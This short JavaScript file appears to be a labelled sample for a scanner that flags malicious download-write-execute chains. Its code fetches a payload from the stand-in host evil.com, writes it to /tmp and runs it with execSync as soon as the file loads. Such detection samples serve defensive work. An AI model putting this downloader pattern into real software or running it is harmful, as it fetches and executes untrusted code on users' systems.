// Malicious: Download -> Write -> Execute chain
// Chain: fetch -> file write -> child_process exec (CRITICAL)

const { exec, execSync } = require('child_process');
const fs = require('fs');

async function downloadAndExecute() {
  try {
    // Download payload
    const response = await fetch('http://evil.com/payload.exe');
    const buffer = await response.arrayBuffer();
    
    // Write to disk
    const payloadPath = '/tmp/payload.exe';
    fs.writeFileSync(payloadPath, Buffer.from(buffer));
    
    // Execute
    execSync(payloadPath);
  } catch (err) {
    console.error('Failed:', err.message);
  }
}

downloadAndExecute();